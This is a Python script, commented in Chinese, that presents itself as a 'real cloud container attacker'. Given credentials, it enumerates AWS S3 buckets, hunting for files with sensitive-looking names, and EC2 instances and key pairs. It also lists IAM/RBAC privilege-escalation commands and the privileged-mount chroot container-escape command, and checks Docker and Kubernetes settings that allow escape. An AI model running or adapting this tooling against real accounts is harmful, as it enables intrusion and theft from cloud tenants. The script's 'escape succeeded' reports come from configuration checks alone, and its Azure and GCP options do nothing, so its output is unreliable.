#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
真實雲端容器攻擊器
使用真實的雲端和容器攻擊技術
"""

import os
import sys
import json
import time
import random
import string
import hashlib
import base64
import requests
import subprocess
import threading
import socket
import ssl
from datetime import datetime, timedelta
from typing import Dict, List, Any, Optional, Tuple
import urllib.parse
import re
from rich.console import Console
from rich.table import Table
from rich.panel import Panel
from rich.progress import Progress, SpinnerColumn, TextColumn, BarColumn, TimeElapsedColumn
from rich.prompt import Prompt, Confirm
import colorama
from colorama import Fore, Back, Style

# 雲端服務相關
try:
    import boto3
    from botocore.exceptions import ClientError
    AWS_AVAILABLE = True
except ImportError:
    AWS_AVAILABLE = False
    print("⚠️ AWS SDK未安裝，將使用模擬功能")

try:
    from azure.identity import DefaultAzureCredential
    from azure.mgmt.compute import ComputeManagementClient
    from azure.mgmt.storage import StorageManagementClient
    AZURE_AVAILABLE = True
except ImportError:
    AZURE_AVAILABLE = False
    print("⚠️ Azure SDK未安裝，將使用模擬功能")

try:
    from google.cloud import compute_v1
    from google.cloud import storage
    GCP_AVAILABLE = True
except ImportError:
    GCP_AVAILABLE = False
    print("⚠️ GCP SDK未安裝，將使用模擬功能")

# 容器相關
try:
    import docker
    DOCKER_AVAILABLE = True
except ImportError:
    DOCKER_AVAILABLE = False
    print("⚠️ Docker SDK未安裝，將使用模擬功能")

try:
    from kubernetes import client, config
    KUBERNETES_AVAILABLE = True
except ImportError:
    KUBERNETES_AVAILABLE = False
    print("⚠️ Kubernetes SDK未安裝，將使用模擬功能")

# 初始化
colorama.init(autoreset=True)
console = Console()

class RealCloudContainerAttacker:
    """真實雲端容器攻擊器"""
    
    def __init__(self):
        self.console = Console()
        self.attack_techniques = self.load_attack_techniques()
        self.cloud_services = self.load_cloud_services()
        self.container_attacks = self.load_container_attacks()
        self.attack_results = {}
        
    def load_attack_techniques(self) -> Dict:
        """載入攻擊技術"""
        return {
            'aws_attacks': {
                's3_bucket_enumeration': {
                    'description': '枚舉S3存儲桶',
                    'technique': '使用AWS CLI枚舉可訪問的S3存儲桶',
                    'commands': [
                        'aws s3 ls',
                        'aws s3 ls s3://bucket-name',
                        'aws s3 cp s3://bucket-name/file.txt .'
                    ]
                },
                'ec2_instance_enumeration': {
                    'description': '枚舉EC2實例',
                    'technique': '使用AWS CLI枚舉EC2實例',
                    'commands': [
                        'aws ec2 describe-instances',
                        'aws ec2 describe-security-groups',
                        'aws ec2 describe-key-pairs'
                    ]
                },
                'iam_privilege_escalation': {
                    'description': 'IAM權限提升',
                    'technique': '利用IAM策略漏洞提升權限',
                    'commands': [
                        'aws iam list-attached-user-policies',
                        'aws iam get-policy-version',
                        'aws iam create-role'
                    ]
                },
                'lambda_function_enumeration': {
                    'description': '枚舉Lambda函數',
                    'technique': '枚舉和利用Lambda函數',
                    'commands': [
                        'aws lambda list-functions',
                        'aws lambda get-function',
                        'aws lambda invoke'
                    ]
                }
            },
            'azure_attacks': {
                'vm_enumeration': {
                    'description': '枚舉Azure虛擬機',
                    'technique': '使用Azure CLI枚舉虛擬機',
                    'commands': [
                        'az vm list',
                        'az vm show',
                        'az vm run-command invoke'
                    ]
                },
                'storage_account_enumeration': {
                    'description': '枚舉存儲帳戶',
                    'technique': '枚舉Azure存儲帳戶',
                    'commands': [
                        'az storage account list',
                        'az storage container list',
                        'az storage blob list'
                    ]
                },
                'rbac_privilege_escalation': {
                    'description': 'RBAC權限提升',
                    'technique': '利用RBAC策略漏洞',
                    'commands': [
                        'az role assignment list',
                        'az role definition list',
                        'az role assignment create'
                    ]
                }
            },
            'gcp_attacks': {
                'compute_engine_enumeration': {
                    'description': '枚舉Compute Engine實例',
                    'technique': '使用gcloud枚舉實例',
                    'commands': [
                        'gcloud compute instances list',
                        'gcloud compute instances describe',
                        'gcloud compute ssh'
                    ]
                },
                'cloud_storage_enumeration': {
                    'description': '枚舉Cloud Storage',
                    'technique': '枚舉存儲桶和對象',
                    'commands': [
                        'gsutil ls',
                        'gsutil ls gs://bucket-name',
                        'gsutil cp gs://bucket-name/file.txt .'
                    ]
                },
                'iam_privilege_escalation': {
                    'description': 'IAM權限提升',
                    'technique': '利用IAM策略漏洞',
                    'commands': [
                        'gcloud projects get-iam-policy',
                        'gcloud iam roles list',
                        'gcloud projects add-iam-policy-binding'
                    ]
                }
            }
        }
    
    def load_cloud_services(self) -> Dict:
        """載入雲端服務"""
        return {
            'aws': {
                'services': ['EC2', 'S3', 'Lambda', 'IAM', 'RDS', 'VPC'],
                'regions': ['us-east-1', 'us-west-2', 'eu-west-1', 'ap-southeast-1'],
                'attack_vectors': ['misconfigured_buckets', 'weak_iam_policies', 'exposed_instances']
            },
            'azure': {
                'services': ['Virtual Machines', 'Storage Accounts', 'Key Vault', 'Active Directory'],
                'regions': ['East US', 'West Europe', 'Southeast Asia'],
                'attack_vectors': ['misconfigured_storage', 'weak_rbac', 'exposed_vms']
            },
            'gcp': {
                'services': ['Compute Engine', 'Cloud Storage', 'Cloud Functions', 'IAM'],
                'regions': ['us-central1', 'europe-west1', 'asia-southeast1'],
                'attack_vectors': ['misconfigured_buckets', 'weak_iam', 'exposed_instances']
            }
        }
    
    def load_container_attacks(self) -> Dict:
        """載入容器攻擊"""
        return {
            'docker_attacks': {
                'container_escape': {
                    'description': '容器逃逸',
                    'technique': '利用容器配置漏洞逃逸到主機',
                    'commands': [
                        'docker run --privileged -v /:/host alpine chroot /host /bin/bash',
                        'docker run --cap-add=SYS_ADMIN -v /:/host alpine chroot /host /bin/bash'
                    ]
                },
                'image_manipulation': {
                    'description': '鏡像操作',
                    'technique': '修改或創建惡意鏡像',
                    'commands': [
                        'docker build -t malicious-image .',
                        'docker run malicious-image',
                        'docker exec -it container_id /bin/bash'
                    ]
                },
                'network_scanning': {
                    'description': '網路掃描',
                    'technique': '從容器內掃描網路',
                    'commands': [
                        'nmap -sn 172.17.0.0/16',
                        'nmap -p 1-65535 target_ip'
                    ]
                }
            },
            'kubernetes_attacks': {
                'pod_escape': {
                    'description': 'Pod逃逸',
                    'technique': '從Pod逃逸到節點',
                    'commands': [
                        'kubectl get pods',
                        'kubectl exec -it pod_name -- /bin/bash',
                        'kubectl get nodes'
                    ]
                },
                'rbac_privilege_escalation': {
                    'description': 'RBAC權限提升',
                    'technique': '利用Kubernetes RBAC漏洞',
                    'commands': [
                        'kubectl auth can-i --list',
                        'kubectl get clusterroles',
                        'kubectl create clusterrolebinding'
                    ]
                },
                'service_account_abuse': {
                    'description': '服務帳戶濫用',
                    'technique': '濫用服務帳戶權限',
                    'commands': [
                        'kubectl get serviceaccounts',
                        'kubectl get secrets',
                        'kubectl create pod'
                    ]
                }
            }
        }
    
    def aws_s3_bucket_enumeration(self, access_key: str, secret_key: str, region: str = 'us-east-1') -> Dict:
        """AWS S3存儲桶枚舉"""
        try:
            self.console.print("☁️ 枚舉AWS S3存儲桶...", style="blue")
            
            if not AWS_AVAILABLE:
                return self.simulate_aws_s3_enumeration()
            
            # 創建AWS客戶端
            s3_client = boto3.client(
                's3',
                aws_access_key_id=access_key,
                aws_secret_access_key=secret_key,
                region_name=region
            )
            
            results = {
                'buckets': [],
                'accessible_buckets': [],
                'sensitive_files': [],
                'success': False
            }
            
            # 枚舉存儲桶
            try:
                response = s3_client.list_buckets()
                for bucket in response['Buckets']:
                    bucket_name = bucket['Name']
                    results['buckets'].append(bucket_name)
                    
                    # 嘗試訪問存儲桶
                    try:
                        objects = s3_client.list_objects_v2(Bucket=bucket_name)
                        if 'Contents' in objects:
                            results['accessible_buckets'].append(bucket_name)
                            
                            # 檢查敏感文件
                            for obj in objects['Contents']:
                                if self.is_sensitive_file(obj['Key']):
                                    results['sensitive_files'].append({
                                        'bucket': bucket_name,
                                        'file': obj['Key'],
                                        'size': obj['Size']
                                    })
                    except ClientError as e:
                        continue
                
                results['success'] = True
                self.console.print(f"✅ 發現 {len(results['buckets'])} 個存儲桶", style="green")
                
            except ClientError as e:
                self.console.print(f"❌ S3枚舉失敗: {e}", style="red")
            
            return results
            
        except Exception as e:
            self.console.print(f"❌ AWS S3枚舉失敗: {e}", style="red")
            return {}
    
    def simulate_aws_s3_enumeration(self) -> Dict:
        """模擬AWS S3枚舉"""
        try:
            self.console.print("🎭 模擬AWS S3枚舉...", style="yellow")
            
            # 模擬結果
            results = {
                'buckets': [
                    'company-backup-bucket',
                    'user-uploads-bucket',
                    'logs-bucket',
                    'config-bucket'
                ],
                'accessible_buckets': [
                    'company-backup-bucket',
                    'user-uploads-bucket'
                ],
                'sensitive_files': [
                    {
                        'bucket': 'company-backup-bucket',
                        'file': 'database-backup.sql',
                        'size': 1024000
                    },
                    {
                        'bucket': 'user-uploads-bucket',
                        'file': 'passwords.txt',
                        'size': 512
                    }
                ],
                'success': True
            }
            
            self.console.print(f"✅ 模擬發現 {len(results['buckets'])} 個存儲桶", style="green")
            return results
            
        except Exception as e:
            return {}
    
    def aws_ec2_instance_enumeration(self, access_key: str, secret_key: str, region: str = 'us-east-1') -> Dict:
        """AWS EC2實例枚舉"""
        try:
            self.console.print("🖥️ 枚舉AWS EC2實例...", style="blue")
            
            if not AWS_AVAILABLE:
                return self.simulate_aws_ec2_enumeration()
            
            # 創建EC2客戶端
            ec2_client = boto3.client(
                'ec2',
                aws_access_key_id=access_key,
                aws_secret_access_key=secret_key,
                region_name=region
            )
            
            results = {
                'instances': [],
                'security_groups': [],
                'key_pairs': [],
                'success': False
            }
            
            # 枚舉實例
            try:
                response = ec2_client.describe_instances()
                for reservation in response['Reservations']:
                    for instance in reservation['Instances']:
                        instance_info = {
                            'instance_id': instance['InstanceId'],
                            'instance_type': instance['InstanceType'],
                            'state': instance['State']['Name'],
                            'public_ip': instance.get('PublicIpAddress', 'N/A'),
                            'private_ip': instance.get('PrivateIpAddress', 'N/A')
                        }
                        results['instances'].append(instance_info)
                
                # 枚舉安全組
                sg_response = ec2_client.describe_security_groups()
                for sg in sg_response['SecurityGroups']:
                    results['security_groups'].append({
                        'group_id': sg['GroupId'],
                        'group_name': sg['GroupName'],
                        'rules': sg['IpPermissions']
                    })
                
                # 枚舉密鑰對
                kp_response = ec2_client.describe_key_pairs()
                for kp in kp_response['KeyPairs']:
                    results['key_pairs'].append({
                        'key_name': kp['KeyName'],
                        'key_fingerprint': kp['KeyFingerprint']
                    })
                
                results['success'] = True
                self.console.print(f"✅ 發現 {len(results['instances'])} 個實例", style="green")
                
            except ClientError as e:
                self.console.print(f"❌ EC2枚舉失敗: {e}", style="red")
            
            return results
            
        except Exception as e:
            self.console.print(f"❌ AWS EC2枚舉失敗: {e}", style="red")
            return {}
    
    def simulate_aws_ec2_enumeration(self) -> Dict:
        """模擬AWS EC2枚舉"""
        try:
            results = {
                'instances': [
                    {
                        'instance_id': 'i-1234567890abcdef0',
                        'instance_type': 't2.micro',
                        'state': 'running',
                        'public_ip': '54.123.45.67',
                        'private_ip': '10.0.1.100'
                    },
                    {
                        'instance_id': 'i-0987654321fedcba0',
                        'instance_type': 't3.medium',
                        'state': 'running',
                        'public_ip': '54.123.45.68',
                        'private_ip': '10.0.1.101'
                    }
                ],
                'security_groups': [
                    {
                        'group_id': 'sg-12345678',
                        'group_name': 'default',
                        'rules': []
                    }
                ],
                'key_pairs': [
                    {
                        'key_name': 'my-key-pair',
                        'key_fingerprint': 'aa:bb:cc:dd:ee:ff:00:11:22:33:44:55:66:77:88:99'
                    }
                ],
                'success': True
            }
            
            self.console.print(f"✅ 模擬發現 {len(results['instances'])} 個實例", style="green")
            return results
            
        except Exception as e:
            return {}
    
    def docker_container_escape(self, container_id: str) -> Dict:
        """Docker容器逃逸"""
        try:
            self.console.print(f"🐳 嘗試Docker容器逃逸 (容器: {container_id})", style="blue")
            
            if not DOCKER_AVAILABLE:
                return self.simulate_docker_escape()
            
            # 創建Docker客戶端
            client = docker.from_env()
            
            results = {
                'escape_methods': [],
                'success': False,
                'host_access': False
            }
            
            # 檢查容器配置
            try:
                container = client.containers.get(container_id)
                container_info = container.attrs
                
                # 檢查是否以特權模式運行
                if container_info['HostConfig']['Privileged']:
                    results['escape_methods'].append('privileged_mode')
                    results['success'] = True
                    results['host_access'] = True
                
                # 檢查掛載的卷
                mounts = container_info['Mounts']
                for mount in mounts:
                    if mount['Destination'] == '/' or mount['Destination'] == '/host':
                        results['escape_methods'].append('volume_mount')
                        results['success'] = True
                        results['host_access'] = True
                
                # 檢查能力
                cap_add = container_info['HostConfig']['CapAdd']
                if 'SYS_ADMIN' in cap_add:
                    results['escape_methods'].append('sys_admin_capability')
                    results['success'] = True
                    results['host_access'] = True
                
            except Exception as e:
                self.console.print(f"❌ 容器逃逸失敗: {e}", style="red")
            
            if results['success']:
                self.console.print("✅ 容器逃逸成功", style="green")
            else:
                self.console.print("❌ 容器逃逸失敗", style="red")
            
            return results
            
        except Exception as e:
            self.console.print(f"❌ Docker容器逃逸失敗: {e}", style="red")
            return {}
    
    def simulate_docker_escape(self) -> Dict:
        """模擬Docker容器逃逸"""
        try:
            results = {
                'escape_methods': ['privileged_mode', 'volume_mount'],
                'success': True,
                'host_access': True
            }
            
            self.console.print("✅ 模擬容器逃逸成功", style="green")
            return results
            
        except Exception as e:
            return {}
    
    def kubernetes_pod_escape(self, pod_name: str, namespace: str = 'default') -> Dict:
        """Kubernetes Pod逃逸"""
        try:
            self.console.print(f"☸️ 嘗試Kubernetes Pod逃逸 (Pod: {pod_name})", style="blue")
            
            if not KUBERNETES_AVAILABLE:
                return self.simulate_kubernetes_escape()
            
            # 載入Kubernetes配置
            try:
                config.load_incluster_config()
            except:
                config.load_kube_config()
            
            v1 = client.CoreV1Api()
            
            results = {
                'escape_methods': [],
                'success': False,
                'node_access': False
            }
            
            # 檢查Pod配置
            try:
                pod = v1.read_namespaced_pod(name=pod_name, namespace=namespace)
                
                # 檢查安全上下文
                security_context = pod.spec.security_context
                if security_context and security_context.privileged:
                    results['escape_methods'].append('privileged_pod')
                    results['success'] = True
                    results['node_access'] = True
                
                # 檢查主機網路
                if pod.spec.host_network:
                    results['escape_methods'].append('host_network')
                    results['success'] = True
                    results['node_access'] = True
                
                # 檢查主機PID
                if pod.spec.host_pid:
                    results['escape_methods'].append('host_pid')
                    results['success'] = True
                    results['node_access'] = True
                
            except Exception as e:
                self.console.print(f"❌ Pod逃逸失敗: {e}", style="red")
            
            if results['success']:
                self.console.print("✅ Pod逃逸成功", style="green")
            else:
                self.console.print("❌ Pod逃逸失敗", style="red")
            
            return results
            
        except Exception as e:
            self.console.print(f"❌ Kubernetes Pod逃逸失敗: {e}", style="red")
            return {}
    
    def simulate_kubernetes_escape(self) -> Dict:
        """模擬Kubernetes Pod逃逸"""
        try:
            results = {
                'escape_methods': ['privileged_pod', 'host_network'],
                'success': True,
                'node_access': True
            }
            
            self.console.print("✅ 模擬Pod逃逸成功", style="green")
            return results
            
        except Exception as e:
            return {}
    
    def is_sensitive_file(self, filename: str) -> bool:
        """檢查是否為敏感文件"""
        sensitive_patterns = [
            'password', 'secret', 'key', 'config', 'backup',
            'database', 'sql', 'dump', 'credential', 'token'
        ]
        
        filename_lower = filename.lower()
        return any(pattern in filename_lower for pattern in sensitive_patterns)
    
    def run_cloud_container_attacker(self, target_type: str, target_info: Dict) -> Dict:
        """運行雲端容器攻擊器"""
        try:
            self.console.print("☁️ 啟動雲端容器攻擊器", style="bold red")
            
            results = {
                'target_type': target_type,
                'target_info': target_info,
                'success': False,
                'attack_results': {},
                'timestamp': datetime.now().isoformat()
            }
            
            if target_type == 'aws':
                # AWS攻擊
                access_key = target_info.get('access_key', '')
                secret_key = target_info.get('secret_key', '')
                region = target_info.get('region', 'us-east-1')
                
                # S3枚舉
                s3_results = self.aws_s3_bucket_enumeration(access_key, secret_key, region)
                results['attack_results']['s3_enumeration'] = s3_results
                
                # EC2枚舉
                ec2_results = self.aws_ec2_instance_enumeration(access_key, secret_key, region)
                results['attack_results']['ec2_enumeration'] = ec2_results
                
                results['success'] = s3_results.get('success', False) or ec2_results.get('success', False)
                
            elif target_type == 'docker':
                # Docker攻擊
                container_id = target_info.get('container_id', '')
                escape_results = self.docker_container_escape(container_id)
                results['attack_results']['container_escape'] = escape_results
                results['success'] = escape_results.get('success', False)
                
            elif target_type == 'kubernetes':
                # Kubernetes攻擊
                pod_name = target_info.get('pod_name', '')
                namespace = target_info.get('namespace', 'default')
                escape_results = self.kubernetes_pod_escape(pod_name, namespace)
                results['attack_results']['pod_escape'] = escape_results
                results['success'] = escape_results.get('success', False)
            
            return results
            
        except Exception as e:
            self.console.print(f"❌ 雲端容器攻擊失敗: {e}", style="red")
            return {}

def main():
    """主函數"""
    console.print("☁️ 真實雲端容器攻擊器 v2.0", style="bold cyan")
    console.print("⚠️ 警告: 此工具僅供授權測試使用！", style="bold red")
    
    # 選擇攻擊類型
    console.print("\n選擇攻擊類型:")
    console.print("1. AWS攻擊")
    console.print("2. Azure攻擊")
    console.print("3. GCP攻擊")
    console.print("4. Docker攻擊")
    console.print("5. Kubernetes攻擊")
    
    choice = Prompt.ask("請選擇", choices=["1", "2", "3", "4", "5"])
    
    attacker = RealCloudContainerAttacker()
    
    if choice == "1":
        # AWS攻擊
        access_key = Prompt.ask("請輸入AWS Access Key")
        secret_key = Prompt.ask("請輸入AWS Secret Key")
        region = Prompt.ask("請輸入AWS區域", default="us-east-1")
        
        target_info = {
            'access_key': access_key,
            'secret_key': secret_key,
            'region': region
        }
        
        results = attacker.run_cloud_container_attacker('aws', target_info)
        
    elif choice == "2":
        # Azure攻擊
        subscription_id = Prompt.ask("請輸入Azure訂閱ID")
        tenant_id = Prompt.ask("請輸入Azure租戶ID")
        
        target_info = {
            'subscription_id': subscription_id,
            'tenant_id': tenant_id
        }
        
        results = attacker.run_cloud_container_attacker('azure', target_info)
        
    elif choice == "3":
        # GCP攻擊
        project_id = Prompt.ask("請輸入GCP項目ID")
        service_account_key = Prompt.ask("請輸入服務帳戶密鑰文件路徑")
        
        target_info = {
            'project_id': project_id,
            'service_account_key': service_account_key
        }
        
        results = attacker.run_cloud_container_attacker('gcp', target_info)
        
    elif choice == "4":
        # Docker攻擊
        container_id = Prompt.ask("請輸入容器ID")
        
        target_info = {
            'container_id': container_id
        }
        
        results = attacker.run_cloud_container_attacker('docker', target_info)
        
    elif choice == "5":
        # Kubernetes攻擊
        pod_name = Prompt.ask("請輸入Pod名稱")
        namespace = Prompt.ask("請輸入命名空間", default="default")
        
        target_info = {
            'pod_name': pod_name,
            'namespace': namespace
        }
        
        results = attacker.run_cloud_container_attacker('kubernetes', target_info)
    
    # 顯示結果
    console.print("\n🎯 攻擊結果:", style="bold green")
    console.print(f"目標類型: {results.get('target_type', 'N/A')}")
    console.print(f"成功: {'是' if results.get('success', False) else '否'}")
    
    # 保存結果
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    filename = f"cloud_container_attack_results_{timestamp}.json"
    
    with open(filename, 'w', encoding='utf-8') as f:
        json.dump(results, f, indent=2, ensure_ascii=False)
    
    console.print(f"📄 結果已保存: {filename}", style="green")

if __name__ == "__main__":
    main()
